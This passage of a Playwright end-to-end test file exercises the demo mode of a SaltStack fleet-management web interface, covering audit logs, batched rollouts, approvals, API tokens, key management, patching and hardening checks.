  await page.getByRole('link', { name: 'Audit log' }).click()
  await expect(page.getByRole('button', { name: /demo ok cmd\.run → list:web-01/ })).toBeVisible()
  await page.getByLabel('Outcome').selectOption('denied')
  await page.getByRole('button', { name: 'Search', exact: true }).click()
  await expect(page.getByRole('button', { name: /vic denied cmd\.run → db-01/ })).toBeVisible()
  await expect(page.getByRole('button', { name: /demo ok/ })).toHaveCount(0)

  const download = page.waitForEvent('download')
  await page.getByRole('button', { name: 'Export CSV' }).click()
  const lines = (await readFile(await (await download).path(), 'utf8')).trim().split('\r\n')
  expect(lines[0]).toBe('id,at,username,role,client,function,target,target_type,arguments,jid,outcome,error,ip')
  expect(lines.slice(1).every((l) => l.includes(',denied,'))).toBe(true)
})

test('the demo has a team to manage and a System page', async ({ page }) => {
  await openDemo(page, '/users')
  await expect(page.getByText('Vic Viewer')).toBeVisible()
  await page.getByLabel('Role of vic').selectOption('operator')
  await expect(page.getByLabel('Role of vic')).toHaveValue('operator')
  // an operator can be limited to some minions
  await expect(page.getByRole('button', { name: 'Change what otto can run on' })).toContainText('web-*')
  await page.getByRole('button', { name: 'Change what vic can run on' }).click()
  await page.getByLabel('Target').fill('G@roles:db')
  await page.getByLabel('Match by').selectOption('compound')
  await page.getByRole('button', { name: 'Limit to this target' }).click()
  await expect(page.getByRole('button', { name: 'Change what vic can run on' })).toContainText('compound:G@roles:db')
  // and it's in the audit log
  await page.getByRole('link', { name: 'Audit log' }).click()
  await expect(page.getByRole('button', { name: /demo ok user\.set_role → vic/ })).toBeVisible()
  await expect(page.getByRole('button', { name: /demo ok user\.set_scope → vic/ })).toBeVisible()

  await page.getByRole('link', { name: 'System' }).click()
  await expect(page.getByText('Connected').first()).toBeVisible()
  await expect(page.getByText('salt-master.lab.internal').first()).toBeVisible()
})

test('a command rolls out in batches from Run, and stops when a minion fails', async ({ page }) => {
  await openDemo(page, `/run?${new URLSearchParams({ tgt: 'web-*', fun: 'cmd.run', args: "'uptime'" })}`)
  await page.getByLabel('Roll out in batches').check()
  await page.getByLabel('Batch size').fill('1')
  await page.getByLabel('Why').fill('Check uptime one by one')
  await page.getByRole('button', { name: /^Start rollout on 2/ }).click()
  // it changes minions, so it's confirmed like any other run
  await page.getByRole('button', { name: 'Start rollout on 2', exact: true }).last().click()
  await expect(page).toHaveURL(/\/changes\/\d+$/)
  await expect(page.getByText('Check uptime one by one')).toBeVisible()
  await expect(page.getByText('done', { exact: true })).toBeVisible()
  await expect(page.getByText('2 ok')).toBeVisible()
  await expect(page.getByText('Batch 2')).toBeVisible()

  // nginx won't restart on web-02 in the demo: the rollout stops there
  await page.goto(`/run?${new URLSearchParams({ tgt: 'web-*', fun: 'service.restart', args: 'nginx' })}`)
  await page.getByLabel('Roll out in batches').check()
  await page.getByLabel('Batch size').fill('1')
  await page.getByLabel('Why').fill('Restart nginx')
  await page.getByRole('button', { name: /^Start rollout on 2/ }).click()
  await page.getByRole('button', { name: 'Start rollout on 2', exact: true }).last().click()
  await expect(page.getByText('stopped', { exact: true })).toBeVisible()
  await expect(page.getByText('1 minion failed (web-02); at most 0 allowed')).toBeVisible()
  await expect(page.getByText('1 ok · 1 failed')).toBeVisible()

  // from there, the same call again on the minion it didn't get through, with the same batches
  await page.getByRole('button', { name: 'Retry on 1' }).click()
  await expect(page).toHaveURL(/\/run\?/)
  await expect(page.getByRole('textbox', { name: /^Target/ })).toHaveValue('web-02')
  await expect(page.getByLabel('Function')).toHaveValue('service.restart')
  await expect(page.getByLabel('Arguments')).toHaveValue('nginx')
  await expect(page.getByLabel('Roll out in batches')).toBeChecked()
  await expect(page.getByLabel('Batch size')).toHaveValue('1')
  await expect(page.getByLabel('Why')).toHaveValue(/^Retry of change #\d+: Restart nginx$/)
})

test("an operator's change waits for an admin's approval", async ({ page }) => {
  await openDemo(page, '/changes')
  await expect(page.getByText('Waiting for approval (1)')).toBeVisible()
  await page.getByRole('link', { name: /#2 pkg\.install/ }).first().click()
  await expect(page.getByText('Nothing runs until it is approved.')).toBeVisible()
  await page.getByRole('button', { name: 'Approve' }).click()
  await expect(page.getByText('done', { exact: true })).toBeVisible()
  await expect(page.getByText('Approved')).toBeVisible()
  // and it's in the audit log
  await page.getByRole('link', { name: 'Audit log' }).click()
  await expect(page.getByRole('button', { name: /demo ok change\.approve → #2 pkg\.install/ })).toBeVisible()
})

test('a branch of the states can be previewed against base', async ({ page }) => {
  await openDemo(page, '/compliance')
  await page.getByRole('link', { name: 'Preview a branch' }).click()
  await expect(page.getByLabel('Branch')).toHaveValue('nginx-tls')
  await page.getByLabel('Target').fill('web-*')
  await page.getByRole('button', { name: 'Preview' }).click()
  await expect(page.getByText('2 of 2 minions would differ')).toBeVisible()
  const web01 = page.getByRole('listitem').filter({ has: page.getByRole('link', { name: 'web-01' }) })
  await expect(web01.getByText('/etc/nginx/conf.d/tls.conf', { exact: true })).toBeVisible()
  await expect(web01.getByText('new, would change')).toBeVisible()
  await expect(web01.getByText('not applied any more')).toBeVisible()
})

test('API tokens are shown once and can be revoked', async ({ page }) => {
  await openDemo(page, '/tokens')
  await expect(page.getByText('gitlab: deploy pipeline')).toBeVisible()
  await page.getByLabel('Token name').fill('nightly report')
  await page.getByRole('button', { name: 'Make a token' }).click()
  await expect(page.getByRole('heading', { name: 'Token for nightly report' })).toBeVisible()
  await expect(page.getByLabel('API token')).toHaveText(/^ss_[\w-]{43}$/)
  await page.getByRole('button', { name: 'Done' }).click()
  const row = page.getByRole('listitem').filter({ hasText: 'nightly report' })
  await expect(row).toContainText('never used')
  await row.getByRole('button', { name: 'Revoke' }).click()
  await page.getByRole('button', { name: 'Revoke', exact: true }).last().click()
  await expect(page.getByText('nightly report')).toHaveCount(0)
})

test('an interrupted dpkg is explained, with the command that repairs it', async ({ page }) => {
  // worker-01 restarted in the middle of an upgrade in the demo
  await openDemo(page, `/run?${new URLSearchParams({ tgt: 'worker-01', tgt_type: 'list', fun: 'pkg.upgrade' })}`)
  await page.getByRole('button', { name: 'Run on 1' }).click()
  await expect(page.getByText('1/1 returned')).toBeVisible()
  const note = page.getByRole('note', { name: 'dpkg was interrupted' })
  await expect(note).toContainText('dpkg was interrupted on 1 minion')
  await expect(note).toContainText('worker-01')

  // a rollout that fails on it says so too, and the repair names the change
  await page.goto(`/run?${new URLSearchParams({ tgt: 'worker-01', tgt_type: 'list', fun: 'pkg.upgrade' })}`)
  await page.getByLabel('Roll out in batches').check()
  await page.getByLabel('Why').fill('Patch the worker')
  await page.getByRole('button', { name: /^Start rollout on 1/ }).click()
  await expect(page).toHaveURL(/\/changes\/\d+$/)
  await expect(note).toContainText('dpkg was interrupted on 1 minion')
  await note.getByRole('link', { name: 'Repair dpkg on 1' }).click()
  await expect(page).toHaveURL(/\/run\?/)
  await expect(page.getByRole('textbox', { name: /^Target/ })).toHaveValue('worker-01')
  await expect(page.getByLabel('Function')).toHaveValue('cmd.run')
  await expect(page.getByLabel('Arguments')).toHaveValue(`'dpkg --force-confold --configure -a' env='{"DEBIAN_FRONTEND":"noninteractive"}'`)
  await page.getByRole('button', { name: 'Run on 1' }).click()
  await expect(page.getByText('1/1 returned')).toBeVisible()
  await expect(note).toHaveCount(0)

  // then the upgrade goes through (in the page: a reload would start the demo over)
  await page.getByLabel('Function').fill('pkg.upgrade')
  await page.getByLabel('Arguments').fill('')
  await page.getByRole('button', { name: 'Run on 1' }).click()
  await expect(page.getByText('1/1 returned')).toBeVisible()
  await expect(page.getByText('libssl3t64').first()).toBeVisible()
  await expect(note).toHaveCount(0)
})

test('run previews the target and shows results', async ({ page }) => {
  await openDemo(page, '/run?tgt=web-*&fun=test.ping')
  await expect(page.getByText('2 minions:')).toBeVisible()
  await page.getByRole('button', { name: 'Run on 2' }).click()
  await expect(page.getByText('2/2 returned')).toBeVisible()
})

test('results can be grouped by identical output', async ({ page }) => {
  await openDemo(page, '/run?tgt=*&fun=test.version')
  await page.getByRole('button', { name: 'Run on 6' }).click()
  await page.getByRole('button', { name: /By output \(2\)/ }).click()
  await expect(page.getByText(/2 different outputs from 5 minions/)).toBeVisible()
  const biggest = page.getByRole('button', { name: /4 minions/ })
  await expect(biggest).toContainText('3007.1')
  await expect(page.getByRole('button', { name: /1 minion\b/ })).toContainText('mon-01')
  // the odd one out becomes the next target
  await page.getByRole('button', { name: 'Run on these 1' }).click()
  await expect(page.getByLabel('Target')).toHaveValue('mon-01')
  await expect(page.getByText('1 minion:')).toBeVisible()
})

test('risky commands on many minions need the count typed', async ({ page }) => {
  await openDemo(page, "/run?tgt=*&fun=cmd.run&args='uptime'")
  await page.getByRole('button', { name: 'Run on 6' }).click()
  const dialog = page.getByRole('heading', { name: 'Confirm run' }).locator('xpath=ancestor::div[contains(@class,"shadow-2xl")]')
  const confirm = dialog.getByRole('button', { name: 'Run on 6' })
  await expect(confirm).toBeDisabled()
  await dialog.getByRole('textbox').fill('6')
  await expect(confirm).toBeEnabled()
  await confirm.click()
  await expect(page.getByText(/\d\/6 returned/)).toBeVisible()
})

test('patches flag the upgrades that fix known vulnerabilities', async ({ page }) => {
  await openDemo(page, '/patches')
  await page.getByRole('button', { name: 'Scan for updates' }).click()
  const openssl = page.getByRole('row').filter({ has: page.getByRole('cell', { name: 'openssl', exact: true }) })
  await expect(openssl.getByRole('link', { name: /Critical/ })).toHaveAttribute('href', '/vulnerabilities?q=DEMO-2026-0101')
  await expect(page.getByRole('row').filter({ has: page.getByRole('cell', { name: 'tzdata', exact: true }) })).toBeVisible()
  await page.getByText(/Fixes vulnerabilities \(\d+\)/).click()
  await expect(openssl).toBeVisible()
  await expect(page.getByRole('cell', { name: 'tzdata', exact: true })).toHaveCount(0)

  // an upgrade that stops short of the fixed version doesn't count
  await expect(page.getByRole('cell', { name: 'kernel', exact: true })).toHaveCount(0)
  await page.getByText(/Fixes vulnerabilities/).click()
  await page.getByRole('button', { name: 'By minion' }).click()
  await page.getByRole('button', { name: /mon-01/ }).click()
  await expect(page.getByText('fix needs 5.14.0-503.15.1.el9_5')).toBeVisible()
  await page.getByRole('button', { name: 'By package' }).click()
  await page.getByText(/Fixes vulnerabilities/).click()

  // one click upgrades only those, only where they fix something
  await page.getByRole('button', { name: 'Upgrade security fixes' }).click()
  await expect(page.getByRole('heading', { name: 'Upgrade security fixes on 2 minions' })).toBeVisible()
  await expect(page.getByText('pkg.install pkgs=["libssl3t64","nginx","openssl"] only_upgrade=True')).toBeVisible()
  await expect(page.getByText('Afterwards, their package inventory is refreshed')).toBeVisible()
  await page.getByRole('button', { name: 'Upgrade 2 minions' }).click()
  await expect(page.getByText('2/2 returned')).toBeVisible()
  // then the package inventory is refreshed for the vulnerability report
  await expect(page.getByText('Package inventory refreshed on 2 minions')).toBeVisible()
})

test('compliance check groups minions', async ({ page }) => {
  await openDemo(page, '/compliance')
  await page.getByRole('button', { name: 'Check now' }).click()
  await expect(page.getByRole('button', { name: /Remediate \d+ drifted/ })).toBeVisible()
  await expect(page.getByText('Checked')).toBeVisible()
})

test('command palette jumps to a minion', async ({ page }) => {
  await openDemo(page)
  await page.keyboard.press('ControlOrMeta+k')
  await page.getByPlaceholder(/Jump to a page or minion/).fill('db-01')
  // minions load when the palette opens; wait until the match is offered
  await expect(page.getByRole('button', { name: 'db-01' })).toBeVisible()
  await page.keyboard.press('Enter')
  await expect(page).toHaveURL(/\/minions\/db-01$/)
  await expect(page.getByRole('heading', { name: 'db-01' })).toBeVisible()
  // reopening starts with an empty query
  await page.keyboard.press('ControlOrMeta+k')
  await expect(page.getByPlaceholder(/Jump to a page or minion/)).toHaveValue('')
})

test('a saved target is offered on Run and in the command palette', async ({ page }) => {
  await openDemo(page, '/run?tgt=web-*')
  await page.getByTitle('Save this target').click()
  await page.getByPlaceholder('Name, e.g. webservers').fill('webservers')
  await page.getByRole('button', { name: 'Save target' }).click()
  await page.reload()
  await page.getByLabel('Target').fill('db-01')
  await page.getByRole('button', { name: 'webservers', exact: true }).click()
  await expect(page.getByLabel('Target')).toHaveValue('web-*')
  await page.keyboard.press('ControlOrMeta+k')
  await page.getByPlaceholder(/Jump to a page or minion/).fill('webservers')
  await page.keyboard.press('Enter')
  await expect(page).toHaveURL(/tgt=web-\*/)
})

test('enroll dialog starts clean every time it opens', async ({ page }) => {
  await openDemo(page, '/keys')
  await page.getByRole('button', { name: 'Enroll minion' }).click()
  await page.getByPlaceholder('web-03').fill('edge-99')
  await expect(page.getByText('sh /tmp/bootstrap-salt.sh -i edge-99')).toBeVisible()
  await page.getByRole('button', { name: 'Close' }).click()
  await page.getByRole('button', { name: 'Enroll minion' }).click()
  await expect(page.getByPlaceholder('web-03')).toHaveValue('')
})

test('picked keys are accepted, rejected or deleted together after a look at them', async ({ page }) => {
  await openDemo(page, '/keys')
  await page.getByRole('checkbox', { name: 'Select all 2 pending keys' }).check()
  await expect(page.getByText('2 selected')).toBeVisible()
  await page.getByRole('button', { name: 'Accept 2 keys' }).click()
  // the dialog names them, with their fingerprints, before anything happens
  const keys = page.getByRole('list', { name: 'Keys' })
  await expect(keys.getByRole('listitem')).toHaveCount(2)
  await expect(keys).toContainText('edge-lon-01')
  await expect(keys).toContainText('worker-02')
  await expect(page.getByRole('heading', { name: /Pending approval\s*2/ })).toBeVisible()
  await page.getByRole('button', { name: 'Accept 2 keys' }).last().click()
  await expect(page.getByText('No minions waiting')).toBeVisible()
  await expect(page.getByRole('heading', { name: /Accepted\s*8/ })).toBeVisible()

  // two accepted ones, rejected together
  await page.getByRole('checkbox', { name: 'Select web-01' }).check()
  await page.getByRole('checkbox', { name: 'Select web-02' }).check()
  await page.getByRole('button', { name: 'Reject 2 keys' }).click()
  await expect(page.getByText(/These minions will be refused/)).toBeVisible()
  await page.getByRole('button', { name: 'Reject 2 keys' }).last().click()
  await expect(page.getByRole('heading', { name: /Rejected & denied\s*4/ })).toBeVisible()
  await expect(page.getByRole('heading', { name: /Accepted\s*6/ })).toBeVisible()

  // and deleted from there; cancelling first changes nothing
  await page.getByRole('checkbox', { name: 'Select all 4 rejected and denied keys' }).check()
  await page.getByRole('button', { name: 'Delete 4 keys' }).click()
  await page.getByRole('button', { name: 'Cancel' }).click()
  await expect(page.getByRole('heading', { name: /Rejected & denied\s*4/ })).toBeVisible()
  await page.getByRole('button', { name: 'Delete 4 keys' }).click()
  await page.getByRole('button', { name: 'Delete 4 keys' }).last().click()
  await expect(page.getByRole('heading', { name: /Rejected & denied/ })).toBeHidden()
  // deleting mon-01's denied key left its accepted one
  await expect(page.getByRole('heading', { name: /Accepted\s*6/ })).toBeVisible()
  await expect(page.getByRole('checkbox', { name: 'Select mon-01' })).toBeVisible()
})

test('a reinstalled minion shows both keys, and its new key replaces the old one', async ({ page }) => {
  await openDemo(page, '/keys')
  // mon-01's new key is denied; its row also shows the accepted key it would replace
  const row = page.getByRole('listitem').filter({ has: page.getByRole('button', { name: 'Replace accepted key' }) })
  await expect(row).toContainText('mon-01')
  await expect(row.getByRole('button', { name: /^Show the whole new fingerprint of mon-01: ([0-9a-f]{2}:){7}[0-9a-f]{2}…$/ })).toBeVisible()
  await row.getByRole('button', { name: /^Show the whole accepted fingerprint of mon-01/ }).click()
  await expect(row.getByRole('button', { name: /^Hide the whole accepted fingerprint of mon-01: ([0-9a-f]{2}:){31}[0-9a-f]{2}$/ })).toBeVisible()
  await expect(row.getByRole('button', { name: 'Copy the new fingerprint of mon-01' })).toBeVisible()

  await row.getByRole('button', { name: 'Replace accepted key' }).click()
  const fingers = page.getByRole('definition')
  await expect(fingers).toHaveCount(2)
  const [newer, older] = [await fingers.nth(0).textContent(), await fingers.nth(1).textContent()]
  expect(newer).not.toBe(older)
  await page.getByRole('button', { name: 'Replace key' }).click()
  await expect(page.getByRole('heading', { name: /Rejected & denied\s*1/ })).toBeVisible()
  // mon-01 stays accepted, now with the new key
  await expect(page.getByRole('heading', { name: /Accepted\s*6/ })).toBeVisible()
  await expect(page.getByRole('button', { name: 'Replace accepted key' })).toBeHidden()
})

test('an enrollment window accepts the new keys that match it', async ({ page }) => {
  await openDemo(page, '/keys')
  await page.getByLabel('Minion ids like').fill('*')
  await page.getByRole('button', { name: 'Open a window' }).click()
  await expect(page.getByText(/The pattern has to name the minions/)).toBeVisible()
  await page.getByLabel('Minion ids like').fill('edge-*')
  await page.getByRole('button', { name: 'Open a window' }).click()
  await expect(page.getByText('accepted 1 of 10: edge-lon-01')).toBeVisible()
  await expect(page.getByRole('heading', { name: /Accepted\s*7/ })).toBeVisible()
  // worker-02 doesn't match and still waits
  await expect(page.locator('li', { hasText: 'worker-02' }).getByRole('button', { name: 'Accept' })).toBeVisible()
  await page.getByRole('button', { name: 'Close', exact: true }).click()
  await expect(page.getByText('closed', { exact: true })).toBeVisible()
})

test('keys of minions quiet for long can be deleted together', async ({ page }) => {
  await openDemo(page, '/keys')
  await expect(page.getByRole('heading', { name: 'Quiet for a while (1)' })).toBeVisible()
  await expect(page.getByText(/last answered/)).toBeVisible()
  // 180 days is longer than cache-01 has been quiet
  await page.getByLabel('Quiet for at least').selectOption('180')
  await expect(page.getByText('Every accepted minion answered within the last 180 days.')).toBeVisible()
  await page.getByLabel('Quiet for at least').selectOption('30')
  await page.getByRole('button', { name: 'Delete key', exact: true }).click()
  await page.getByRole('heading', { name: 'Delete 1 key?' }).waitFor()
  await page.getByRole('button', { name: 'Delete key', exact: true }).last().click()
  await expect(page.getByRole('heading', { name: /Accepted\s*5/ })).toBeVisible()
  await expect(page.getByRole('heading', { name: 'Quiet for a while (0)' })).toBeVisible()
})

test('the weekly report shows how the fleet did and can be sent now', async ({ page }) => {
  await openDemo(page, '/notifications')
  await expect(page.getByText(/^Weekly report: 6 minions, \d+ failed jobs?, \d+ critical vulnerabilit(y|ies)$/)).toBeVisible()
  await expect(page.getByText('Minions: 6 accepted, 1 not answering, 1 quiet for 30+ days')).toBeVisible()
  await page.getByRole('button', { name: 'Send now' }).click()
  await expect(page.getByRole('button', { name: 'Sent' })).toBeVisible()
})

test('hardening checks score the minions and say who fails what', async ({ page }) => {
  await openDemo(page, '/compliance')
  await page.getByRole('link', { name: 'Hardening checks' }).click()
  // Compliance has a target field too: wait until the page has changed
  await expect(page.getByRole('heading', { name: 'Hardening checks', level: 1 })).toBeVisible()
  await page.getByLabel('Match by').selectOption('list')
  await page.getByLabel('Target').fill('web-01,web-02,db-01')
  await expect(page.getByText('3 minions:')).toBeVisible()
  await page.getByRole('button', { name: 'Run the checks' }).click()
  // db-01 has a setuid shell in /tmp; web-02 takes SSH passwords
  await expect(page.locator('li', { hasText: 'No setuid programs in temporary directories' }).getByText('fails on 1')).toBeVisible()
  await expect(page.locator('li', { hasText: 'SSH takes keys, not passwords' }).locator('p.font-mono')).toHaveText('web-02')
  await expect(page.locator('li', { has: page.getByRole('link', { name: 'db-01' }) }).getByText('93%')).toBeVisible()
  const download = page.waitForEvent('download')
  await page.getByRole('button', { name: 'Evidence (CSV)' }).click()
  expect((await download).suggestedFilename()).toMatch(/^hardening-\d{4}-\d{2}-\d{2}\.csv$/)
})

test('the map groups minions and colours them by the chosen state', async ({ page }) => {
  await openDemo(page, '/map')
  const net = page.getByRole('region', { name: 'Network (/24): 10.0.2.0/24' })
  await expect(net.getByRole('link', { name: 'cache-01: not answering' })).toBeVisible()
  await page.getByLabel('Colour by').selectOption('vulns')
  await expect(page.getByRole('link', { name: /^db-01: \d+ critical$/ })).toBeVisible()
  await page.getByLabel('Group by').selectOption('os')
  await expect(page.getByRole('region', { name: /^Operating system: Rocky/ })).toBeVisible()
  await page.getByRole('link', { name: /^db-01:/ }).click()
  await expect(page).toHaveURL(/\/minions\/db-01$/)
})

test('the other masters show on the overview, and admins add them on System', async ({ page }) => {
  await openDemo(page, '/')
  const all = page.locator('table', { hasText: 'Awaiting approval' })
  await expect(all.getByRole('row', { name: /prod-us/ })).toContainText('48')
  await expect(all.getByRole('row', { name: /lab/ })).toContainText('No answer within 5 seconds')
  await page.getByText('demo', { exact: true }).first().click()
  await expect(page.getByRole('link', { name: 'prod-us' })).toBeVisible()

  await page.goto('/system')
  const addPeer = page.locator('form', { has: page.getByLabel('Instance name') }).getByRole('button', { name: 'Add', exact: true })
  await page.getByLabel('Instance name').fill('prod-ap')
  await page.getByLabel('Instance address').fill('https://salt-ap.example.com')
  await page.getByLabel('API token from there').fill('nope')
  await addPeer.click()
  await expect(page.getByText(/it starts with ss_/)).toBeVisible()
  await page.getByLabel('API token from there').fill('ss_demo')
  await addPeer.click()
  await expect(page.getByText('https://salt-ap.example.com')).toBeVisible()
  await page.getByRole('button', { name: 'Remove prod-ap' }).click()
  await expect(page.getByText('https://salt-ap.example.com')).toHaveCount(0)
})

test('schedules wait for a maintenance window, and Run says when the next one opens', async ({ page }) => {
  await openDemo(page, '/schedules')
  await expect(page.getByRole('listitem').filter({ hasText: 'Weekly patch scan' }).getByTitle('Waits for this maintenance window when it comes due outside it')).toContainText('Patch nights')

  await page.goto('/run')
  await expect(page.getByRole('status').filter({ hasText: 'maintenance window' })).toContainText(/Patch nights|Inside the maintenance window/)

  await page.goto('/system')
  await page.getByLabel('Window name').fill('Every day')
  for (const day of ['Mon', 'Wed', 'Fri', 'Sat', 'Sun']) await page.getByRole('button', { name: day, exact: true }).click()
  await page.getByLabel('Opens at').fill('00:00')
  await page.getByLabel('Window length').selectOption('1440')
  await page.locator('form', { has: page.getByLabel('Window name') }).getByRole('button', { name: 'Add', exact: true }).click()
  await expect(page.getByText('Every day 00:00 for 24 h')).toBeVisible()
  await expect(page.getByText(/^open until/)).toBeVisible()
  await page.getByRole('button', { name: 'Remove Every day' }).click()
  await expect(page.getByText('Every day 00:00 for 24 h')).toHaveCount(0)
})

test('accepting a pending key moves it to accepted', async ({ page }) => {
  await openDemo(page, '/keys')
  const pending = page.locator('li', { hasText: 'worker-02' })
  await pending.getByRole('button', { name: 'Accept' }).click()
  await expect(page.getByRole('heading', { name: /Accepted\s*7/ })).toBeVisible()
})

test('pillar view picks the first minion by default', async ({ page }) => {
  await openDemo(page, '/files')
  await page.getByRole('button', { name: 'Pillar by minion' }).click()
  await expect(page.getByRole('combobox')).toHaveValue('cache-01')
  await expect(page.getByText('ntp_servers:')).toBeVisible()
})

test('orchestrate selects the first orchestration and dry-runs it', async ({ page }) => {
  await openDemo(page, '/orchestrate')
  await expect(page.getByText('salt://orch/deploy.sls')).toBeVisible()
  await page.getByRole('button', { name: 'Dry-run orchestration' }).click()
  await expect(page.getByText('succeeded')).toBeVisible()
  await expect(page.locator('li', { hasText: 'apply_common' }).getByText('salt.state')).toBeVisible()
})

test('failed minions can be retried and results downloaded', async ({ page }) => {
  await openDemo(page, '/run?tgt=web-*&fun=nope.missing')
  await page.getByRole('button', { name: 'Run on 2' }).click()
  await expect(page.getByText('2/2 returned')).toBeVisible()

  const download = page.waitForEvent('download')
  await page.getByRole('button', { name: 'Download results as CSV' }).click()
  const file = await download
  expect(file.suggestedFilename()).toMatch(/^job-\d+\.csv$/)
  const csv = await readFile(await file.path(), 'utf8')
  expect(csv).toContain("web-01,failed,,,,,'nope.missing' is not available.")

  // change the form, then retry: it targets the failed minions with the original function
  await page.getByLabel('Function').fill('test.ping')
  await page.getByRole('button', { name: 'Retry 2 failed' }).click()
  await expect(page.getByLabel('Target')).toHaveValue('web-01,web-02')
  await expect(page.getByLabel('Match by')).toHaveValue('list')
  await expect(page.getByLabel('Function')).toHaveValue('nope.missing')
})

test('running jobs are listed and can be stopped', async ({ page }) => {
  await openDemo(page, '/run?tgt=web-*&fun=test.sleep&args=120')
  await page.getByRole('button', { name: 'Run on 2' }).click()
  await page.getByRole('link', { name: 'Jobs' }).click()
  const running = page.getByRole('listitem').filter({ hasText: 'still running on web-01, web-02' })
  await expect(running).toBeVisible()
  await running.getByRole('button', { name: 'Stop' }).click()
  await page.getByRole('button', { name: 'Stop on 2' }).click()
  await expect(page.getByText('No jobs are running.')).toBeVisible()
})

test('a job can be stopped from its page', async ({ page }) => {
  await openDemo(page, '/run?tgt=web-*&fun=test.sleep&args=120')
  await page.getByRole('button', { name: 'Run on 2' }).click()
  await page.getByRole('link', { name: 'Open job' }).click()
  await expect(page.getByText('Still running on web-01, web-02')).toBeVisible()
  await page.getByRole('button', { name: 'Stop', exact: true }).click()
  await page.getByRole('button', { name: 'Stop on 2' }).click()
  await expect(page.getByText('No return from: web-01, web-02')).toBeVisible()
})

test('failures across the fleet are grouped by state and error, and run again on just those minions', async ({ page }) => {
  await openDemo(page, '/')
  await page.getByRole('link', { name: 'Failures' }).click()
  await expect(page.getByRole('heading', { name: 'Failures' })).toBeVisible()

  // web-* got the TLS states before the branch was merged; web-02's nginx doesn't start
  const tls = page.getByRole('listitem', { name: /^state\.apply webserver\.tls: No matching sls found/ })
  const nginx = page.getByRole('listitem', { name: /^service\.running nginx: Job for nginx\.service failed/ })
  await expect(tls).toContainText('on 2 minions: web-01, web-02')
  await expect(tls).toContainText('didn’t get to its states')
  await expect(nginx).toContainText('on 1 minion: web-02')
  await expect(nginx).toContainText('in webserver')

  // a line opens to each minion's job
  await tls.getByRole('button', { name: /state\.apply webserver\.tls/ }).click()
  await expect(tls.getByRole('list', { name: 'Minions' }).getByRole('listitem')).toHaveCount(2)
  await expect(tls.getByRole('link', { name: /^state\.apply · jid \d+$/ }).first()).toBeVisible()

  // the filter finds minions, states and errors
  await page.getByRole('textbox', { name: 'Filter failures' }).fill('nginx.service')
  await expect(tls).toHaveCount(0)
  await expect(nginx).toBeVisible()
  await page.getByRole('textbox', { name: 'Filter failures' }).fill('mon-01')
  await expect(page.getByText('No failure matches the filter')).toBeVisible()
  await page.getByRole('textbox', { name: 'Filter failures' }).fill('')

  // run the state's SLS again on just that minion
  await nginx.getByRole('button', { name: 'Run again on 1' }).click()
  await expect(page).toHaveURL(/\/run\?tgt=web-02&tgt_type=list&fun=state\.apply&args=webserver$/)
  await page.goBack()
  await page.getByRole('listitem', { name: /^service\.running nginx/ }).getByRole('button', { name: 'Dry run' }).click()
  await expect(page).toHaveURL(/args=webserver%20test%3DTrue$/)
})
